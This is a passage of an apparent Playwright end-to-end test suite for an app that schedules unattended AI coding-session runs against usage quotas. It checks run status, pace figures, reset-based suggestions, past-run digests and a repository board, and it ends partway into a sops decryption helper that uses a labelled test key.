  const onYouLink = overview.getByTestId('autopilot-overview-on-you');
  await expect(onYouLink).toHaveText('1 on you');
  await expect(onYouLink).toHaveAttribute('href', `/work/${graph}?view=autopilot#autopilot-waiting`);
  await onYouLink.click();
  await expect(run.locator('#autopilot-waiting').getByTestId('autopilot-waiting-on-you')).toBeInViewport();

  // Stuck long enough, it ends, and says what it was waiting on.
  await page.request.post('/_mock/nothing-ready', { data: { graph, end: true } });
  await page.goto(`/work/${graph}?view=autopilot`);
  await expect(run).toHaveCount(0);
  const past = page.getByTestId('autopilot').getByTestId('autopilot-past-runs');
  await expect(past.getByTestId('autopilot-past-how')).toHaveAttribute('data-reason', 'stuck');
  await expect(past.getByTestId('autopilot-past-how')).toHaveAttribute(
    'title',
    'Ended after 12 hours with nothing it could start and nothing of its own to move it',
  );
  await expect(past.getByTestId('autopilot-waiting-on-you').getByTestId('autopilot-waiting-item')).toHaveText(['Design']);
  await expect(past.getByTestId('autopilot-state')).toHaveCount(0);
});

test('the run going shows its window, pace and sessions as figures and a table', async ({ page }) => {
  const name = await workGraph(page, ['Parser', 'Docs']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const ids: Record<string, string> = Object.fromEntries(
    (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items.map((i: { id: string; title: string }) => [i.title, i.id]),
  );
  const account = (await (await page.request.get('/api/v1/credentials')).json()).find((c: { name: string }) => c.name === 'Personal').id;
  await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, { data: { account, slots: 3 } });
  const ends = new Date(Date.now() + 5 * 3600_000).toISOString();
  await page.request.post(`/api/v1/work/graphs/${graph}/autopilot/runs`, { data: { ends_at: ends } });
  const first = await createSession(page, 'Write the parser');
  const second = await createSession(page, 'Write the docs');
  await page.request.post('/_mock/autopilot-run', {
    data: {
      graph,
      pace: { rate: 0.061, rate_by: 'spend', others: 0.012, need: 0.14, target: 2, waiting: 'every slot it may fill is taken' },
      sessions: [
        { session_id: first, title: 'Write the parser', phase: 'working', item_id: ids.Parser, slot_seconds: 3900 },
        { session_id: second, title: 'Write the docs', phase: 'parked', item_id: ids.Docs, woken: true, told_to_wrap_up_at: new Date().toISOString(), slot_seconds: 600 },
      ],
    },
  });
  const resets = new Date(Date.now() + 2 * 3600_000).toISOString();
  await page.request.post('/_mock/quotas', {
    data: [
      {
        credential_id: account,
        kind: 'claude',
        name: 'Personal',
        limited: false,
        resets_at: null,
        windows: [{ window: 'five_hour', utilization: 0.42, resets_at: resets, status: 'allowed' }],
        observed_at: new Date().toISOString(),
      },
    ],
  });
  try {
    await page.goto(`/work/${graph}?view=autopilot`);
    const run = page.getByTestId('autopilot').getByTestId('autopilot-run');
    await expect(run.getByTestId('autopilot-state')).toHaveText('waiting: every slot it may fill is taken');
    await expect(run.getByTestId('autopilot-time-left')).toHaveText(/^4 h 5\d min$/);

    // The window as a meter, from the account's quota.
    await expect(run.getByTestId('autopilot-window-used')).toHaveText('42%');
    await expect(run.getByTestId('autopilot-window-left')).toHaveText('58%');
    await expect(run.getByTestId('autopilot-window-resets')).not.toBeEmpty();

    // Pace as label and value.
    await expect(run.getByTestId('autopilot-pace-rate')).toHaveText('6.1%/h by spend');
    await expect(run.getByTestId('autopilot-pace-others')).toHaveText('1.2%/h');
    await expect(run.getByTestId('autopilot-pace-need')).toHaveText('14.0%');
    await expect(run.getByTestId('autopilot-pace-target')).toHaveText('2');
    await expect(run.getByTestId('autopilot-pace-taken')).toHaveText('1');
    await expect(run.getByTestId('autopilot-pace-slots')).toHaveText('3');

    // Sessions as rows: phase, session, item, slot time and flags.
    const rows = run.getByTestId('autopilot-run-session');
    await expect(rows).toHaveCount(2);
    const parser = rows.filter({ hasText: 'Write the parser' });
    await expect(parser.getByRole('link', { name: 'Write the parser' })).toHaveAttribute('href', `/sessions/${first}`);
    await expect(parser.getByTestId('autopilot-session-item').getByRole('link')).toHaveAttribute('href', `/work/${graph}?item=${ids.Parser}`);
    await expect(parser.getByTestId('autopilot-session-slot-time')).toHaveText('1 h 5 min');
    await expect(parser.getByTestId('autopilot-session-flag')).toHaveCount(0);
    const docs = rows.filter({ hasText: 'Write the docs' });
    await expect(docs.getByTestId('autopilot-session-item')).toHaveText('Docs');
    await expect(docs.getByTestId('autopilot-session-slot-time')).toHaveText('10 min');
    await expect(docs.getByTestId('autopilot-session-flag')).toHaveText(['woken', 'wrap-up told']);

    // The home card has the same figures in brief: sessions against target and slots, and the window's meter.
    await page.goto('/');
    const overview = page.locator(`[data-testid="autopilot-overview-run"][data-graph="${name}"]`);
    await expect(overview.getByTestId('autopilot-slots-figure')).toHaveText('1 / 2 / 3');
    await expect(overview.getByTestId('autopilot-slots-strip').locator('span')).toHaveCount(3);
    await expect(overview.getByTestId('autopilot-window-used')).toHaveText('42%');
    // With nothing waiting on you, the runtime's reason still shows.
    await expect(overview.getByTestId('autopilot-overview-state')).toHaveText('waiting: every slot it may fill is taken');
    await expect(overview.getByTestId('autopilot-overview-on-you')).toHaveCount(0);
  } finally {
    await page.request.post('/_mock/quotas', { data: [] });
    const run = (await (await page.request.get(`/api/v1/work/graphs/${graph}/autopilot`)).json()).run;
    await page.request.post(`/api/v1/work/autopilot/runs/${run.id}/stop`, { data: { sessions: 'park' } });
  }
});

test('past runs are a table of how each ended and what came of it, with its sessions a click away', async ({ page }) => {
  const name = await workGraph(page, ['Parser', 'Docs']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const ids: Record<string, string> = Object.fromEntries(
    (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items.map((i: { id: string; title: string }) => [i.title, i.id]),
  );
  const account = (await (await page.request.get('/api/v1/credentials')).json()).find((c: { name: string }) => c.name === 'Personal').id;
  await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, { data: { account, slots: 2 } });
  await page.request.post(`/api/v1/work/graphs/${graph}/autopilot/runs`, { data: { ends_at: new Date(Date.now() + 5 * 3600_000).toISOString() } });
  const first = await createSession(page, 'Write the parser');
  const second = await createSession(page, 'Write the docs');
  // The parser's session saw its item done; the docs' handed its item back.
  await page.request.post('/_mock/autopilot-run', {
    data: {
      graph,
      sessions: [
        { session_id: first, title: 'Write the parser', phase: 'parked', item_id: ids.Parser, slot_seconds: 3600 },
        { session_id: second, title: 'Write the docs', phase: 'parked', item_id: ids.Docs, wrapped_up_at: new Date().toISOString(), slot_seconds: 1200 },
      ],
    },
  });
  await page.request.post(`/api/v1/work/items/${ids.Parser}/state`, { data: { state: 'done' } });
  const run = (await (await page.request.get(`/api/v1/work/graphs/${graph}/autopilot`)).json()).run;
  await page.request.post(`/api/v1/work/autopilot/runs/${run.id}/stop`, { data: { sessions: 'park' } });

  await page.goto(`/work/${graph}?view=autopilot`);
  const past = page.getByTestId('autopilot').getByTestId('autopilot-past-runs');
  const row = past.getByTestId('autopilot-past-run');
  await expect(row).toHaveCount(1);
  await expect(row.getByTestId('autopilot-past-started')).not.toBeEmpty();
  await expect(row.getByTestId('autopilot-past-ended')).not.toBeEmpty();
  await expect(row.getByTestId('autopilot-past-how')).toHaveText('stopped');
  await expect(row.getByTestId('autopilot-past-account')).toHaveText('Personal');
  await expect(row.getByTestId('autopilot-past-sessions')).toHaveText('2');
  await expect(row.getByTestId('autopilot-past-done')).toHaveText('1');
  await expect(row.getByTestId('autopilot-past-wrapped-up')).toHaveText('1');
  // No prose about it.
  await expect(past).not.toContainText('its sessions parked');

  // Its sessions show below it on a click, and go again on another.
  await expect(past.getByTestId('autopilot-run-session')).toHaveCount(0);
  await row.getByTestId('autopilot-past-sessions').click();
  await expect(past.getByTestId('autopilot-run-session')).toHaveCount(2);
  await expect(past.getByTestId('autopilot-run-session').filter({ hasText: 'Write the docs' }).getByTestId('autopilot-session-flag')).toContainText(['wrapped up']);
  await row.getByTestId('autopilot-past-sessions').click();
  await expect(past.getByTestId('autopilot-run-session')).toHaveCount(0);
});

test('the usage meter suggests an autopilot run before the weekly reset, started in one click', async ({ page }) => {
  const name = await workGraph(page, []);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const account = (await (await page.request.get('/api/v1/credentials')).json()).find((c: { kind: string }) => c.kind === 'claude');
  await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, { data: { account: account.id, slots: 3 } });
  const at = (hours: number) => new Date(Date.now() + hours * 3600_000).toISOString();
  await page.request.post('/_mock/quotas', {
    data: [
      {
        credential_id: account.id,
        kind: 'claude',
        name: account.name,
        limited: false,
        resets_at: null,
        windows: [
          { window: 'five_hour', utilization: 0.2, resets_at: at(2), status: 'allowed' },
          { window: 'seven_day', utilization: 0.55, resets_at: at(14), status: 'allowed' },
        ],
        observed_at: new Date().toISOString(),
      },
    ],
  });
  const suggestion = { account: account.id, graph_id: graph, graph_name: name, weekly_reset: at(14), left: 0.45, ends_at: at(12), windows: 3, slots: 3, ready: 2 };
  // The work binds: two items, each 1.3% of the week, short of what the windows and the week leave.
  const estimated = {
    estimate: 0.026,
    caps: { windows: 0.26, week: 0.4, work: 0.026, binding: 'work' },
    rate_per_session: 0.01,
    other_use_per_hour: 0.004,
    need: 0.013,
  };
  await page.request.post('/_mock/suggestions', { data: { suggestions: [{ ...suggestion, ...estimated }] } });

  // The sidebar's meter: the home page has another.
  await page.goto('/settings');
  const suggested = page.getByTestId('quota').getByTestId('autopilot-suggestion');
  await expect(suggested.getByTestId('autopilot-suggestion-graph')).toHaveText(name);
  await expect(suggested.getByTestId('autopilot-suggestion-left')).toHaveText('45%');
  await expect(suggested.getByTestId('autopilot-suggestion-windows')).toHaveText('3');
  await expect(suggested.getByTestId('autopilot-suggestion-estimate')).toHaveText('~2.6%');
  // Why: each cap, the binding one marked, and what they go by.
  const caps = suggested.getByTestId('autopilot-suggestion-cap');
  await expect(caps.first()).toBeHidden();
  await suggested.getByText('Why').click();
  await expect(caps).toHaveText(['26%', '40%', /^\s*Binds\s*2\.6%$/]);
  await expect(suggested.locator('[data-binding="true"]')).toHaveAttribute('data-cap', 'work');
  await expect(suggested.getByTestId('autopilot-suggestion-input')).toHaveText(['3', '2', '1.0%/h', '0.4%/h', '1.3%']);
  await suggested.getByTestId('autopilot-suggestion-start').click();
  await expect(suggested).toHaveCount(0);
  const run = (await (await page.request.get(`/api/v1/work/graphs/${graph}/autopilot`)).json()).run;
  expect(Date.parse(run.ends_at)).toBe(Date.parse(suggestion.ends_at));
  await page.request.post(`/api/v1/work/autopilot/runs/${run.id}/stop`, { data: { sessions: 'finish' } });

  // Without an estimate, it shows none and has no why; put off, it stays off until that reset.
  const unknown = { estimate: null, caps: null, rate_per_session: null, other_use_per_hour: null, need: null };
  await page.request.post('/_mock/suggestions', { data: { suggestions: [{ ...suggestion, ...unknown }] } });
  await page.reload();
  await expect(suggested.getByTestId('autopilot-suggestion-estimate')).toHaveText('—');
  await expect(suggested.getByTestId('autopilot-suggestion-left')).toHaveText('45%');
  await expect(suggested.getByTestId('autopilot-suggestion-why')).toHaveCount(0);
  await suggested.getByRole('button', { name: 'Not now' }).click();
  await expect(suggested).toHaveCount(0);
  await page.reload();
  await expect(page.getByTestId('quota')).toHaveCount(1);
  await expect(suggested).toHaveCount(0);
});

test("a held reset's expiry is an end to run until, in the picker and as a suggestion", async ({ page }) => {
  const name = await workGraph(page, ['Overnight']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const account = (await (await page.request.get('/api/v1/credentials')).json()).find((c: { kind: string }) => c.kind === 'claude');
  await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, { data: { account: account.id, slots: 2 } });
  const at = (hours: number) => new Date(Date.now() + hours * 3600_000).toISOString();
  const expires = at(13);
  const reset = (id: string) => ({
    id,
    kind: 'codex_rate_limits',
    label: null,
    count: 1,
    expires_at: expires,
    clears: ['five_hour', 'seven_day'],
    usable_now: null,
    use_requires_limit: null,
  });
  await page.request.post('/_mock/quotas', {
    data: [
      {
        credential_id: account.id,
        kind: 'claude',
        name: account.name,
        limited: false,
        resets_at: null,
        windows: [
          { window: 'five_hour', utilization: 0.2, resets_at: at(2), status: 'allowed' },
          { window: 'seven_day', utilization: 1, resets_at: at(60), status: 'allowed' },
        ],
        observed_at: new Date().toISOString(),
        banked_resets: { count: 2, resets: [reset('a'), reset('b')], observed_at: new Date().toISOString() },
      },
    ],
  });
  try {
    // The end picker offers it among the windows' boundaries, and a run started on it ends then.
    await page.goto(`/work/${graph}?view=autopilot`);
    const start = page.getByTestId('autopilot').getByTestId('autopilot-start');
    await start.getByRole('combobox', { name: 'Until' }).click();
    await page.getByRole('option', { name: /^Until 2 of your resets expire on / }).click();
    await start.getByRole('button', { name: 'Start a run' }).click();
    await expect(page.getByTestId('autopilot').getByTestId('autopilot-run')).toBeVisible();
    const run = (await (await page.request.get(`/api/v1/work/graphs/${graph}/autopilot`)).json()).run;
    expect(Date.parse(run.ends_at)).toBe(Date.parse(expires));
    await page.request.post(`/api/v1/work/autopilot/runs/${run.id}/stop`, { data: { sessions: 'finish' } });

    // Suggested, it says what it ends by.
    const suggestion = {
      account: account.id,
      graph_id: graph,
      graph_name: name,
      weekly_reset: at(60),
      left: 0,
      until: 'reset_expiry',
      ends_at: expires,
      resets_expiring: 2,
      windows: 3,
      slots: 2,
      ready: 1,
      estimate: null,
      caps: null,
      rate_per_session: null,
      other_use_per_hour: null,
      need: null,
    };
    await page.request.post('/_mock/suggestions', { data: { suggestions: [suggestion] } });
    await page.goto('/settings');
    const suggested = page.getByTestId('quota').getByTestId('autopilot-suggestion');
    await expect(suggested.getByTestId('autopilot-suggestion-title')).toHaveText('Autopilot run until your reset expires');
    await expect(suggested.getByText('Run until', { exact: true })).toHaveAttribute('title', /2 resets the account holds expire: lost unless you use it by then/);
    // Put off, it stays off until that expiry, not the weekly reset.
    await suggested.getByRole('button', { name: 'Not now' }).click();
    await expect(suggested).toHaveCount(0);
    const dismissed = await page.evaluate(() => localStorage.getItem('sloppod.autopilot-suggestions-dismissed'));
    expect(JSON.parse(dismissed ?? '[]')).toContain(`${account.id}@${expires}`);
  } finally {
    await page.request.post('/_mock/quotas', { data: [] });
    await page.request.post('/_mock/suggestions', { data: { suggestions: [] } });
  }
});

test('when autopilot is suggested is a setting', async ({ page }) => {
  await page.goto('/settings');
  const setting = page.getByTestId('autopilot-suggestion-setting');
  await expect(setting.getByTestId('autopilot-suggest-hours')).toHaveValue('24');
  await setting.getByTestId('autopilot-suggest-hours').fill('12');
  await setting.getByRole('button', { name: 'Save' }).click();
  await expect
    .poll(async () => (await (await page.request.get('/api/v1/settings')).json()))
    .toMatchObject({ autopilot_suggest_hours: 12 });
  await setting.getByTestId('autopilot-suggest-hours').fill('200');
  await expect(setting.getByRole('button', { name: 'Save' })).toBeDisabled();
});

test('a suggestion comes and goes with the clock, with no quota changing', async ({ page }) => {
  await page.clock.install();
  const name = await workGraph(page, []);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const account = (await (await page.request.get('/api/v1/credentials')).json()).find((c: { kind: string }) => c.kind === 'claude');
  const at = (hours: number) => new Date(Date.now() + hours * 3600_000).toISOString();
  await page.request.post('/_mock/quotas', {
    data: [
      {
        credential_id: account.id,
        kind: 'claude',
        name: account.name,
        limited: false,
        resets_at: null,
        windows: [{ window: 'seven_day', utilization: 0.5, resets_at: at(25), status: 'allowed' }],
        observed_at: new Date().toISOString(),
      },
    ],
  });
  // A day and an hour off: none yet, and the runtime says when to look again.
  await page.request.post('/_mock/suggestions', { data: { suggestions: [], recheck_at: at(1) } });
  await page.goto('/settings');
  const suggested = page.getByTestId('quota').getByTestId('autopilot-suggestion');
  await expect(page.getByTestId('quota')).toHaveCount(1);
  await expect(suggested).toHaveCount(0);

  const suggestion = { account: account.id, graph_id: graph, graph_name: name, weekly_reset: at(25), left: 0.5, ends_at: at(22), windows: 4, estimate: null };
  await page.request.post('/_mock/suggestions', { data: { suggestions: [suggestion], recheck_at: at(21.5) } });
  await page.clock.fastForward('01:00:02');
  await expect(suggested).toHaveCount(1);
  // And gone once its run would be too short.
  await page.request.post('/_mock/suggestions', { data: { suggestions: [] } });
  await page.clock.fastForward('20:30:02');
  await expect(suggested).toHaveCount(0);
});

test('an aimed run can start with a session that grooms what it needs that is not marked', async ({ page }) => {
  const name = await workGraph(page, ['Design', 'Ship']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const ids: Record<string, string> = Object.fromEntries(
    (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items.map((i: { id: string; title: string }) => [i.title, i.id]),
  );
  // Design blocks Ship; only Ship is marked.
  await page.request.post(`/api/v1/work/items/${ids.Design}/blocks`, { data: { item: ids.Ship } });
  await page.request.patch(`/api/v1/work/items/${ids.Ship}`, { data: { unattended: true } });
  const account = (await (await page.request.get('/api/v1/credentials')).json()).find((c: { name: string }) => c.name === 'Personal').id;
  await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, { data: { account, slots: 2 } });

  await page.goto(`/new?item=${ids.Ship}`);
  const offer = page.getByTestId('aimed-run-offer');
  const groom = offer.getByRole('checkbox', { name: 'Groom them' });
  await expect(groom).toBeChecked();
  await offer.getByRole('button', { name: "Run autopilot until it's done" }).click();
  const run = page.getByTestId('autopilot').getByTestId('autopilot-run');
  await expect(run.getByTestId('autopilot-groomer')).toHaveText('grooming');
  await expect(run.getByTestId('autopilot-groomer').getByRole('link')).toHaveAttribute('href', /^\/sessions\/[0-9a-f-]+$/);

  // Once the groomer has left off, the run no longer says it's grooming.
  await page.request.post('/_mock/groomers-done');
  await page.reload();
  await expect(run.getByTestId('autopilot-target')).toHaveText('Ship');
  await expect(run.getByTestId('autopilot-groomer')).toHaveCount(0);

  // Without it, the run starts alone.
  await run.getByRole('button', { name: 'Stop, let its sessions finish' }).click();
  await expect(run).toHaveCount(0);
  await page.goto(`/new?item=${ids.Ship}`);
  await groom.click();
  await offer.getByRole('button', { name: "Run autopilot until it's done" }).click();
  await expect(run.getByTestId('autopilot-target')).toHaveText('Ship');
  await expect(run.getByTestId('autopilot-groomer')).toHaveCount(0);
  // Free the mock account for the tests after.
  await run.getByRole('button', { name: 'Stop, let its sessions finish' }).click();
  await expect(run).toHaveCount(0);
});

test('an active item that still waits on others offers a run aimed at it in its dialog', async ({ page }) => {
  const name = await workGraph(page, ['Epic']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const epic = (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items.find((i: { title: string }) => i.title === 'Epic').id;
  // Epic is under way, and its part isn't done yet.
  const part = await (await page.request.post(`/api/v1/work/graphs/${graph}/items`, { data: { title: 'Part', parent_id: epic } })).json();
  await page.request.patch(`/api/v1/work/items/${part.id}`, { data: { unattended: true } });
  await page.request.post(`/api/v1/work/items/${epic}/state`, { data: { state: 'active' } });
  const account = (await (await page.request.get('/api/v1/credentials')).json()).find((c: { name: string }) => c.name === 'Personal').id;
  await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, { data: { account, slots: 2 } });
  await page.reload();

  const detail = await openWorkItem(page, 'Epic');
  await expect(detail.getByRole('link', { name: 'Start a session' })).toHaveCount(0);
  const offer = detail.getByTestId('aimed-run-offer');
  await expect(offer.getByTestId('autopilot-needs-count')).toHaveText('1');
  await offer.getByRole('button', { name: "Run autopilot until it's done" }).click();
  await expect(page).toHaveURL(new RegExp(`/work/${graph}\\?view=autopilot$`));
  await expect(page.getByTestId('work-item-detail')).toHaveCount(0);
  const run = page.getByTestId('autopilot').getByTestId('autopilot-run');
  await expect(run.getByTestId('autopilot-target')).toHaveText('Epic');
  // Free the mock account for the tests after.
  await run.getByRole('button', { name: 'Stop, let its sessions finish' }).click();
  await expect(run).toHaveCount(0);
});

test("a repository's board shows its sessions with their items, branches, pull requests and plans, linked from sessions and items (ADR 33)", async ({ page }) => {
  const graph = '0192f000-0000-7000-8000-000000000001';
  const title = `Restyle the landing page ${Math.random().toString(36).slice(2, 8)}`;
  const item = await (await page.request.post(`/api/v1/work/graphs/${graph}/items`, { data: { title } })).json();
  await page.request.post(`/api/v1/work/items/${item.id}/links`, {
    data: { kind: 'issue', target: 'immich-app/static-pages#12', role: 'completes' },
  });
  const session = await (
    await page.request.post('/api/v1/sessions', {
      data: { prompt: `Work on "${title}".`, work_item: item.id, grants: [{ capability: 'repo', params: { repo: 'immich-app/static-pages' } }] },
    })
  ).json();
  const files = Array.from({ length: 10 }, (_, i) => `src/routes/page-${i}.svelte`);
  await page.request.post(`/_mock/board?session=${session.id}`, {
    data: {
      branches: [{ branch: session.branch, files }],
      pull_requests: [{ number: 77, branch: session.branch }],
      plans: [{ text: 'Moving the routes under one layout.\nRenaming load().', paths: ['src/routes', 'src/lib/load.ts'], branch: session.branch }],
    },
  });

  // The session's repository leads to its board.
  await page.goto(`/sessions/${session.id}`);
  await page.getByTestId('session-subtitle').getByText('immich-app/static-pages').click();
  await expect(page).toHaveURL(/\/repos\/immich-app\/static-pages$/);
  const row = page.getByTestId('board-session').filter({ hasText: title });
  await expect(row.getByRole('link', { name: '#77' })).toHaveAttribute('href', 'https://github.com/immich-app/static-pages/pull/77');
  await expect(row.getByTestId('board-pr')).toContainText(`${session.branch} → main`);
  const branch = row.getByTestId('board-branch');
  await expect(branch).toContainText('changes 10 files against main, #77');
  await expect(branch.getByText('src/routes/page-0.svelte')).toBeVisible();
  await expect(branch.getByText('src/routes/page-9.svelte')).toBeHidden();
  await branch.getByText('2 more').click();
  await expect(branch.getByText('src/routes/page-9.svelte')).toBeVisible();
  // So is the plan it posted, with the paths it touches.
  const plan = row.getByTestId('board-plan');
  await expect(plan).toContainText(`on ${session.branch}`);
  await expect(plan).toContainText('Renaming load().');
  await expect(plan.getByText('src/lib/load.ts')).toBeVisible();

  // Its item opens in its graph, and the item leads back to the board of the repository it names.
  await row.getByTestId('board-item').getByRole('link', { name: title }).click();
  const detail = page.getByTestId('work-item-detail');
  await expect(detail).toBeVisible();
  await detail.getByTestId('work-item-boards').getByRole('link', { name: 'immich-app/static-pages' }).click();
  await expect(page).toHaveURL(/\/repos\/immich-app\/static-pages$/);
  await expect(page.getByTestId('board-session').filter({ hasText: title })).toBeVisible();

  // Its work leaves the board once the session ends: settled where its turn stops to ask, since a turn still going would
  // unsettle it.
  await expect.poll(async () => (await (await page.request.get(`/api/v1/sessions/${session.id}`)).json()).phase).toBe('waiting');
  await page.request.post(`/_mock/settle?session=${session.id}`);
  await page.reload();
  await expect(page.getByTestId('board-sessions')).toBeVisible();
  await expect(page.getByTestId('board-session').filter({ hasText: title })).toHaveCount(0);
});

/** A run that stopped on `graph`, as the runtime keeps it (#137): see the mock's `autopilotPast`. */
async function pastRun(page: Page, data: object): Promise<{ id: string }> {
  const account = (await (await page.request.get('/api/v1/credentials')).json()).find((c: { kind: string }) => c.kind === 'claude').id;
  return (await page.request.post('/_mock/autopilot-past', { data: { account, ...data } })).json();
}

const hoursFromNow = (hours: number) => new Date(Date.now() + hours * 3600_000).toISOString();

test("an autopilot run's view has its digest, windows and week, and only what its sessions did", async ({ page }) => {
  await lastVisit(page, 3600_000);
  const name = await workGraph(page, ['Run: its item', 'Run: not its item']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const items: { id: string; title: string }[] = (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items;
  const item = (title: string) => items.find((i) => i.title === title)!.id;
  const ours = await quietSession(page, 'run: ours');
  const theirs = await quietSession(page, 'run: theirs');
  const writer = await quietSession(page, 'run: the digest');
  for (const [session, title] of [
    [ours, 'Run: our change'],
    [theirs, 'Run: their change'],
  ]) {
    await mockProposal(page, {
      session,
      kind: 'github.pr.create',
      status: 'pending',
      payload: { repo: 'bo0tzz/sloppod', head: `run-${title.length}-${session.slice(0, 4)}`, base: 'main', title, body: '', draft: false },
    });
    await page.request.post(`/_mock/failure?session=${session}&title=${encodeURIComponent(`The turn failed: ${title}`)}`);
  }
  for (const title of ['Run: its item', 'Run: not its item']) await page.request.post(`/api/v1/work/items/${item(title)}/state`, { data: { state: 'done' } });
  const digest = `## Morning\n\nReview [our change](/sessions/${ours}) first: it moves the code theirs builds on.`;
  const run = await pastRun(page, {
    graph,
    started_at: hoursFromNow(-8),
    stopped_at: hoursFromNow(-0.5),
    stop_reason: 'ended',
    sessions: [{ session_id: ours, item_id: item('Run: its item'), title: 'Our session' }],
    // Started an hour into a window: it went through that one and two more.
    quota_at_start: { five_hour: { utilization: 0.2, resets_at: hoursFromNow(-7) }, seven_day: { utilization: 0.4, resets_at: hoursFromNow(72) } },
    quota_at_stop: { five_hour: { utilization: 0.9, resets_at: hoursFromNow(3) }, seven_day: { utilization: 0.55, resets_at: hoursFromNow(72) } },
    digest_session: writer,
    digest,
    digest_at: hoursFromNow(-0.6),
  });

  // The home page lists it as stopped since the last visit, leading to its view.
  await page.goto('/');
  const listed = page.getByTestId('dashboard-run').and(page.locator(`[data-run="${run.id}"]`));
  await expect(listed).toContainText(name);
  await expect(listed).toContainText('its digest and what it did');
  await listed.getByRole('link').click();
  await expect(page).toHaveURL(new RegExp(`\\?run=${run.id}`));
  await expect(page.getByTestId('session-title')).toHaveText('Autopilot run');

  const view = page.getByTestId('run-view');
  await expect(view.getByTestId('run-view-graph')).toHaveText(name);
  await expect(view.getByTestId('run-view-how')).toHaveText('ended at its time');
  // The digest is at the top, rendered, linking into the list.
  const shown = view.getByTestId('run-view-digest');
  await expect(shown.getByRole('heading', { name: 'Morning' })).toBeVisible();
  await expect(shown.getByRole('link', { name: 'our change' })).toHaveAttribute('href', `/sessions/${ours}`);
  await expect(shown.getByTestId('run-view-digest-session')).toHaveAttribute('href', `/sessions/${writer}`);
  await expect(view.getByTestId('run-view-account')).toHaveText('Personal');
  await expect(view.getByTestId('run-view-windows')).toHaveAttribute('data-count', '3');
  await expect(view.getByTestId('run-view-week')).toHaveText('15% spent, 40% to 55%');

  // The lists keep to its sessions and its items, counted from its start.
  await expect(page.getByTestId('dashboard-since').getByRole('heading')).toHaveText('During the run');
  const toReview = page.getByTestId('dashboard-to-review');
  await expect(toReview.getByTestId('dashboard-proposal').filter({ hasText: 'Run: our change' })).toBeVisible();
  await expect(toReview.getByTestId('dashboard-proposal').filter({ hasText: 'Run: their change' })).toHaveCount(0);
  const failures = page.getByTestId('dashboard-failures');
  await expect(failures.getByTestId('dashboard-failure')).toHaveCount(1);
  await expect(failures).toContainText('Run: our change');
  const done = page.getByTestId('dashboard-done');
  await expect(done.locator('[data-kind="item"]').filter({ hasText: 'Run: its item' })).toBeVisible();
  await expect(done.locator('[data-kind="item"]').filter({ hasText: 'Run: not its item' })).toHaveCount(0);
  await expect(page.getByTestId('work-frontier')).toHaveCount(0);

  // The graph's past runs lead to it too.
  await page.goto(`/work/${graph}?view=autopilot`);
  const past = page.getByTestId('autopilot-past-run').and(page.locator(`[data-run="${run.id}"]`));
  await expect(past.getByTestId('autopilot-past-view')).toHaveText('Digest');
  await past.getByTestId('autopilot-past-view').click();
  await expect(page.getByTestId('run-view')).toHaveAttribute('data-run', run.id);
});

test("a run's view says where its digest is, and the digest can be turned off", async ({ page }) => {
  const name = await workGraph(page, []);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const writer = await quietSession(page, 'run: writing the digest');
  const view = (id: string) => page.goto(`/?run=${id}`);
  const digest = page.getByTestId('run-view-digest');
  const at = { graph, started_at: hoursFromNow(-3), stopped_at: hoursFromNow(-1) };

  await view((await pastRun(page, { ...at, digest_session: writer })).id);
  await expect(digest.getByTestId('run-view-digest-pending').getByRole('link')).toHaveAttribute('href', `/sessions/${writer}`);
  await view((await pastRun(page, { ...at, digest_error: 'no agent' })).id);
  await expect(digest.getByTestId('run-view-digest-error')).toHaveText("The digest session didn't start: no agent");
  // A run from before its quota was kept has no windows or week to show.
  await expect(page.getByTestId('run-view-windows')).toHaveCount(0);
  await expect(page.getByTestId('run-view-week')).toHaveCount(0);
  const stopped = await pastRun(page, { ...at, stop_reason: 'stopped' });
  await view(stopped.id);
  await expect(digest.getByTestId('run-view-digest-none')).toBeVisible();

  // Turned off in the settings, the run's view says so.
  await page.goto(`/work/${graph}?view=autopilot`);
  const settings = page.getByTestId('autopilot-settings');
  await settings.getByTestId('autopilot-digest').click();
  await settings.getByRole('button', { name: 'Save settings' }).click();
  await expect.poll(async () => (await (await page.request.get(`/api/v1/work/graphs/${graph}/autopilot`)).json()).settings.digest).toBe(false);
  await view(stopped.id);
  await expect(digest.getByTestId('run-view-digest-off')).toBeVisible();

  // Someone else's run, or none, isn't there.
  expect((await page.request.get('/api/v1/dashboard?run=00000000-0000-7000-8000-000000000000')).status()).toBe(404);
  expect((await page.request.get(`/api/v1/dashboard?run=${stopped.id}&since=${hoursFromNow(-1)}`)).status()).toBe(400);
});

/** The identity of the mock's `.sops.yaml` recipient (`SOPS_RECIPIENT` in mock/server.mjs): a test key, nothing else's. */
const SOPS_IDENTITY = 'AGE-SECRET-KEY-PQ-1P2ZJRU3S74WLQS58DN7TZYC7N0PZJW5QM88DL9TG5TXQCPAAD37SSH3K3R';

/** What the real `sops` (mise.toml) opens a sealed file to, with the identity: as the cluster would. */
async function sopsDecrypt(sealed: string): Promise<string> {
  const { execFileSync } = await import('node:child_process');
  const { mkdtempSync, writeFileSync, rmSync } = await import('node:fs');
  const { tmpdir } = await import('node:os');
